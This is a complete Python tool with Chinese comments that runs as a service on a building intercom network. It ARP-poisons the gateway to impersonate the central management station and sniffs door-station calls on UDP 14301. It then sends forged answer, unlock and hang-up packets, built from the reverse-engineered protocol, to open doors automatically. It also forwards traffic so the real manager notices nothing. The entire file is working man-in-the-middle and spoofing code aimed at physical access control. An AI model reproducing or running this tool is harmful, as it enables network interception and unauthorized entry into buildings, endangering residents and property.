#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
auto_open.py —— 常驻自动开门服务

监听 UDP 14301，收到任意门口机呼叫后，自动以中心管理机身份完成：
    接听(f0b1) -> 开门(f0a0) -> 挂断(f0b2)

管理机全程照常振铃、照常显示视频，只是"操作"由本程序完成。

换到其他现场只需改下面的「配置区」，其余不用动。

用法：
    python auto_open.py                  # 常驻运行
    python auto_open.py --run-for 600    # 只运行 600 秒（测试用）
    python auto_open.py --listen-only    # 不做 ARP 欺骗（需交换机镜像口）
    python auto_open.py --dry-run        # 打印报文不联网

需要：管理员权限 + Npcap + scapy
"""
import sys, os, time, argparse, threading, signal, traceback
from datetime import datetime
from collections import deque

try:
    from scapy.all import (conf, get_if_hwaddr, get_if_addr, srp, sendp, sniff,
                           Ether, ARP, IP, UDP, Raw)
except ImportError:
    sys.exit("缺少 scapy，请先执行:  pip install scapy")

# ================== 配置区（换现场只改这里） ==================

MANAGER_IP = "192.168.106.38"      # 中心管理机 IP
SERVER_IP  = "192.168.106.37"      # 中心服务器 IP（仅用于识别上报，可留空）
PORT       = 14301                 # 协议端口

# 流程间隔（秒）
DELAY_ANSWER = 2.0                 # 收到呼叫后多久接听
DELAY_OPEN   = 1.0                 # 接听后多久开门
DELAY_HANGUP = 1.0                 # 开门后多久挂断

ANSWER_FIRST = True                # 先接听再开门（关掉则直接开门）

# 允许自动开门的门口机 IP；留空 = 全部允许
WHITELIST = []

# 同一通呼叫的去重时间：门口机振铃时会每 10 秒重发呼叫，靠会话 ID 去重
SESSION_TTL = 120
# 同一门口机两次自动开门的最小间隔（秒），防止短时间反复开门
COOLDOWN = 5

# 只在指定时间段内自动开门，None = 不限制。例：[("07:00", "22:00")]
TIME_WINDOW = None

# 网络参数
POISON_EVERY   = 3.0               # ARP 欺骗刷新间隔
REARP_EVERY    = 300               # 重新解析 MAC 的间隔
SNIFF_RETRY    = 2.0               # 抓包异常后重试间隔

# 日志
LOG_MAX_MB = 20                    # 超过则滚动为 .1

# ============================================================

HERE = os.path.dirname(os.path.abspath(__file__))
LOG_PATH = os.path.join(HERE, "auto_open.log")

_log_lock = threading.Lock()


def _fix_console():
    for s in (sys.stdout, sys.stderr):
        try:
            s.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass


def log(msg):
    line = f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S.%f')[:-3]}] {msg}"
    print(line, flush=True)
    with _log_lock:
        try:
            if os.path.exists(LOG_PATH) and os.path.getsize(LOG_PATH) > LOG_MAX_MB * 1024 * 1024:
                os.replace(LOG_PATH, LOG_PATH + ".1")
        except Exception:
            pass
        try:
            with open(LOG_PATH, "a", encoding="utf-8") as f:
                f.write(line + "\n")
        except Exception:
            pass


# ==================== 协议层 ====================

TAG_CALL   = b"\xf0\xb0"
TAG_ANSWER = b"\xf0\xb1"
TAG_OPEN   = b"\xf0\xa0"
TAG_HANGUP = b"\xf0\xb2"
TAG_REPORT = b"\xf0\x39"


def build_frame(payload, devid, counter):
    total = 0x40 + len(payload)
    b = bytearray(total)
    b[0x00:0x04] = bytes([0x08, 0xFF, 0x01, 0x08])
    b[0x10:0x14] = bytes([0x53, 0x47, 0x00, 0x00])       # "SG"
    b[0x18:0x1C] = bytes([0x41, 0x00, 0x00, 0x00])       # 源地址
    b[0x1E:0x20] = (total - 32).to_bytes(2, "little")     # 载荷长度
    b[0x20:0x24] = (counter & 0xFFFFFFFF).to_bytes(4, "little")
    b[0x24:0x28] = bytes([0x01, 0x01, 0x01, 0x00])
    b[0x28:0x2C] = bytes([0x21, 0x00, 0x01, 0x00])       # 目的地址
    b[0x30:0x34] = bytes([0x65, 0x00, 0x00, 0x00])       # 管理机地址
    b[0x34:0x38] = bytes([0x31, 0x00, 0x01, 0x00])
    b[0x3C:0x40] = devid                                 # 门口机 DevID
    b[0x40:] = payload
    return bytes(b)


def frame_answer(devid, session, counter):
    return build_frame(b"\x21\xaa" + TAG_ANSWER + b"\x00\x01\x05\x00" + session + b"\x04",
                       devid, counter)


def frame_open(devid, counter):
    return build_frame(b"\x21\xaa" + TAG_OPEN + b"\x00\x01\x00\x00", devid, counter)


def frame_hangup(devid, session, counter):
    return build_frame(b"\x21\xaa" + TAG_HANGUP + b"\x00\x01\x04\x00" + session,
                       devid, counter)


def parse_call(pl):
    if len(pl) != 235 or pl[0x42:0x44] != TAG_CALL:
        return None
    return {"devid": pl[0x30:0x34], "session": pl[0x48:0x4C]}


def hexs(b):
    return b.hex(" ")


# ==================== 服务 ====================

class AutoDoor:
    def __init__(self, listen_only=False, run_for=0):
        self.listen_only = listen_only
        self.run_for = run_for
        self.manager = MANAGER_IP
        self.iface = None
        self.our_ip = None
        self.our_mac = None
        self.mgr_mac = None
        self.gw_ip = None
        self.gw_mac = None
        self.prefix = ""

        self.mac_cache = {}
        self.stop = threading.Event()
        self.queue = deque()
        self.q_lock = threading.Lock()
        self.stats = {"seen": 0, "fwd": 0, "drop": 0, "call": 0, "open": 0, "fail": 0}

        self.counter = 0x40
        self.ctl_lock = threading.Lock()
        self.busy = set()              # 正在处理的门口机
        self.handled = {}              # (ip, session) -> ts
        self.last_open = {}            # ip -> ts

    # ---------- 基础 ----------
    def arp_mac(self, ip, timeout=2):
        if ip in self.mac_cache:
            return self.mac_cache[ip]
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                     iface=self.iface, timeout=timeout, retry=2, verbose=0)
        for _, r in ans:
            self.mac_cache[ip] = r.hwsrc.lower()
            return self.mac_cache[ip]
        raise RuntimeError(f"ARP 解析失败: {ip}")

    def next_counter(self):
        with self.ctl_lock:
            c = self.counter
            self.counter = (self.counter + 1) & 0xFFFFFFFF
            return c

    # ---------- 初始化 ----------
    def resolve(self, first=False):
        r = conf.route.route(self.manager)
        self.iface = r[0]
        self.our_ip = get_if_addr(self.iface)
        self.our_mac = get_if_hwaddr(self.iface).lower()
        self.prefix = ".".join(self.our_ip.split(".")[:3]) + "."
        self.mac_cache.clear()
        self.mgr_mac = self.arp_mac(self.manager)

        gw = None
        for r in conf.route.routes:
            if r[3] == self.iface and r[0] == 0 and r[2] not in ("0.0.0.0", self.our_ip):
                gw = r[2]
                break
        if gw is None:
            for r in conf.route.routes:
                if r[3] == self.iface and r[2] not in ("0.0.0.0", self.our_ip):
                    gw = r[2]
                    break

        if gw and not self.listen_only:
            self.gw_ip = gw
            self.gw_mac = self.arp_mac(gw)
        else:
            self.gw_ip = None
            self.gw_mac = None

        if first:
            log(f"网卡     : {self.iface}")
            log(f"本机     : {self.our_ip}  {self.our_mac}")
            log(f"管理机   : {self.manager} -> {self.mgr_mac}")
            log(f"网关     : {self.gw_ip} -> {self.gw_mac}" if self.gw_ip else "网关     : 未启用")

    # ---------- ARP 欺骗 ----------
    def poison_once(self):
        if not self.gw_ip:
            return
        sendp(Ether(dst=self.gw_mac, src=self.our_mac) /
              ARP(op=2, hwsrc=self.our_mac, psrc=self.manager,
                  hwdst=self.gw_mac, pdst=self.gw_ip),
              iface=self.iface, verbose=0)

    def poison_loop(self):
        n = 0
        last_rearp = time.time()
        while not self.stop.is_set():
            try:
                self.poison_once()
                if n == 0 and self.gw_ip:
                    log(f"ARP 欺骗已启动：{self.gw_ip} 认为 {self.manager} 在本机")
            except Exception as e:
                log(f"!! ARP 欺骗失败: {e}")
            n += 1
            if self.gw_ip and time.time() - last_rearp > REARP_EVERY:
                last_rearp = time.time()
                try:
                    self.resolve()
                    log("已刷新管理机/网关 MAC")
                except Exception as e:
                    log(f"!! 刷新 MAC 失败: {e}")
            self.stop.wait(POISON_EVERY)

    def restore(self):
        if not self.gw_ip:
            return
        log("恢复 ARP ...")
        for _ in range(6):
            try:
                sendp(Ether(dst=self.gw_mac, src=self.mgr_mac) /
                      ARP(op=2, hwsrc=self.mgr_mac, psrc=self.manager,
                          hwdst=self.gw_mac, pdst=self.gw_ip),
                      iface=self.iface, verbose=0)
            except Exception:
                pass
            time.sleep(0.4)
        log("ARP 已恢复")

    # ---------- 转发 ----------
    def sender_loop(self):
        while not self.stop.is_set():
            batch = None
            with self.q_lock:
                if self.queue:
                    batch = list(self.queue)
                    self.queue.clear()
            if batch:
                try:
                    sendp(batch, iface=self.iface, verbose=0)
                    self.stats["fwd"] += len(batch)
                except Exception:
                    self.stats["drop"] += len(batch)
                    if self.stats["drop"] % 500 < len(batch):
                        log(f"!! 转发失败累计 {self.stats['drop']} 包")
            time.sleep(0.005)

    def dst_mac_for(self, ip):
        if ip.startswith(self.prefix):
            return self.arp_mac(ip)
        return self.gw_mac or self.arp_mac(ip)

    def send_cmd(self, door_ip, frame, label):
        pkt = (Ether(dst=self.dst_mac_for(door_ip), src=self.our_mac) /
               IP(src=self.manager, dst=door_ip) /
               UDP(sport=PORT, dport=PORT) /
               Raw(frame))
        sendp(pkt, iface=self.iface, verbose=0)
        log(f"TX {label:<4} -> {door_ip}  len={len(frame)}  {hexs(frame)}")

    # ---------- 过滤规则 ----------
    def allow(self, ip):
        if WHITELIST and ip not in WHITELIST:
            return False, "不在白名单"
        if TIME_WINDOW:
            now = datetime.now().strftime("%H:%M")
            ok = any(a <= now <= b for a, b in TIME_WINDOW)
            if not ok:
                return False, f"不在允许时段 {TIME_WINDOW}"
        return True, ""

    # ---------- 收包 ----------
    def handle(self, pkt):
        try:
            if not pkt.haslayer(IP) or not pkt.haslayer(UDP):
                return
            ip = pkt[IP]
            u = pkt[UDP]
            pl = bytes(u.payload) if u.payload else b""

            # 转发：保证管理机正常工作
            if self.gw_ip and ip.dst == self.manager and ip.src != self.our_ip:
                if pkt[Ether].src.lower() != self.our_mac:
                    self.stats["seen"] += 1
                    with self.q_lock:
                        self.queue.append(Ether(dst=self.mgr_mac, src=self.our_mac,
                                                type=0x0800) / ip.copy())

            if len(pl) < 0x44:
                return
            tag = pl[0x42:0x44]

            if ip.dst == self.manager and tag == TAG_CALL:
                self.on_call(ip.src, pl)
            elif ip.src != self.manager:
                if tag == TAG_OPEN and ip.dst == self.manager:
                    log(f"RX 开门回执  from {ip.src}")
                elif tag == TAG_REPORT and SERVER_IP and ip.dst == SERVER_IP:
                    log(f"RX 开门上报  from {ip.src} -> 服务器")
        except Exception:
            log("!! 处理报文异常:\n" + traceback.format_exc())

    def on_call(self, door_ip, pl):
        info = parse_call(pl)
        if not info:
            return
        session = info["session"]
        key = (door_ip, session.hex())

        now = time.time()
        with self.ctl_lock:
            if key in self.handled and now - self.handled[key] < SESSION_TTL:
                return                       # 同一通呼叫的重发，忽略
            self.handled[key] = now
            if door_ip in self.busy:
                return                       # 正在处理，忽略
            if now - self.last_open.get(door_ip, 0) < COOLDOWN:
                log(f"忽略 {door_ip}：冷却中（{COOLDOWN}s）")
                return

        ok, why = self.allow(door_ip)
        if not ok:
            log(f"忽略 {door_ip}：{why}")
            return

        self.stats["call"] += 1
        with self.ctl_lock:
            self.busy.add(door_ip)
        log("=" * 66)
        log(f"收到呼叫  from {door_ip}   devid={info['devid'].hex()}  session={session.hex()}")
        threading.Thread(target=self.flow, args=(door_ip, info), daemon=True).start()

    # ---------- 流程 ----------
    def flow(self, door_ip, info):
        devid, session = info["devid"], info["session"]
        try:
            if ANSWER_FIRST:
                log(f"{DELAY_ANSWER:.1f}s 后接听（{door_ip}）")
                time.sleep(DELAY_ANSWER)
                self.send_cmd(door_ip, frame_answer(devid, session, self.next_counter()),
                              "接听")
                time.sleep(DELAY_OPEN)
            else:
                log(f"{DELAY_ANSWER:.1f}s 后开门（{door_ip}）")
                time.sleep(DELAY_ANSWER)

            self.send_cmd(door_ip, frame_open(devid, self.next_counter()), "开门")

            time.sleep(DELAY_HANGUP)
            self.send_cmd(door_ip, frame_hangup(devid, session, self.next_counter()), "挂断")

            with self.ctl_lock:
                self.last_open[door_ip] = time.time()
                self.stats["open"] += 1
            log(f"完成  {door_ip}  （接听 -> 开门 -> 挂断）")
        except Exception:
            self.stats["fail"] += 1
            log(f"!! {door_ip} 流程异常:\n" + traceback.format_exc())
        finally:
            with self.ctl_lock:
                self.busy.discard(door_ip)

    # ---------- 主循环 ----------
    def run(self):
        self.resolve(first=True)
        if self.gw_ip:
            threading.Thread(target=self.poison_loop, daemon=True).start()
            time.sleep(1.0)
        threading.Thread(target=self.sender_loop, daemon=True).start()

        bpf = f"ether dst {self.our_mac}" if self.gw_ip else f"udp port {PORT}"
        log(f"监听中 ... (BPF: {bpf})")

        deadline = time.time() + self.run_for if self.run_for else None

        def watchdog():
            last = time.time()
            while not self.stop.is_set():
                if deadline and time.time() > deadline:
                    log("到达运行时长，准备退出")
                    self.stop.set()
                    return
                if time.time() - last > 600:
                    last = time.time()
                    s = self.stats
                    log(f"运行中  呼叫={s['call']} 已开={s['open']} 失败={s['fail']} "
                        f"转发={s['fwd']} 丢弃={s['drop']}")
                time.sleep(1)

        threading.Thread(target=watchdog, daemon=True).start()

        while not self.stop.is_set():
            try:
                sniff(iface=self.iface, filter=bpf, prn=self.handle, store=False,
                      stop_filter=lambda p: self.stop.is_set())
            except KeyboardInterrupt:
                log("用户中断")
                self.stop.set()
                break
            except Exception as e:
                log(f"!! 抓包异常: {e}，{SNIFF_RETRY}s 后重试")
                time.sleep(SNIFF_RETRY)
        self.stop.set()


def dry_run():
    devid = bytes.fromhex("2077fc02")
    sess = bytes.fromhex("5dee5c02")
    for name, fr in (("接听 f0b1", frame_answer(devid, sess, 0x40)),
                     ("开门 f0a0", frame_open(devid, 0x45)),
                     ("挂断 f0b2", frame_hangup(devid, sess, 0x46))):
        log(f"--- {name}  len={len(fr)}")
        for i in range(0, len(fr), 16):
            print(f"    {i:04x}  {fr[i:i+16].hex(' ')}")
    log("对照：接听=77B, 开门=72B, 挂断=76B")


def main():
    _fix_console()
    ap = argparse.ArgumentParser()
    ap.add_argument("--listen-only", action="store_true", help="不做 ARP 欺骗（需交换机镜像口）")
    ap.add_argument("--run-for", type=int, default=0, help="运行多少秒后自动退出（0=常驻）")
    ap.add_argument("--dry-run", action="store_true", help="只打印报文，不联网")
    args = ap.parse_args()

    log("=" * 66)
    log("auto_open 常驻服务启动")
    log(f"管理机={MANAGER_IP} 接听={ANSWER_FIRST} 间隔={DELAY_ANSWER}/{DELAY_OPEN}/{DELAY_HANGUP}s "
        f"白名单={WHITELIST or '全部'} 冷却={COOLDOWN}s")

    if args.dry_run:
        dry_run()
        return 0

    svc = AutoDoor(listen_only=args.listen_only, run_for=args.run_for)

    def _sig(*_):
        log("收到退出信号")
        svc.stop.set()

    for s in ("SIGINT", "SIGTERM"):
        try:
            signal.signal(getattr(signal, s), _sig)
        except Exception:
            pass

    code = 0
    try:
        svc.run()
    except RuntimeError as e:
        log(f"启动失败: {e}")
        code = 1
    except Exception:
        log("异常退出:\n" + traceback.format_exc())
        code = 1
    finally:
        svc.stop.set()
        time.sleep(0.3)
        svc.restore()
        s = svc.stats
        log(f"退出  呼叫={s['call']} 已开={s['open']} 失败={s['fail']} "
            f"转发={s['fwd']} 丢弃={s['drop']}")
    return code


if __name__ == "__main__":
    sys.exit(main())
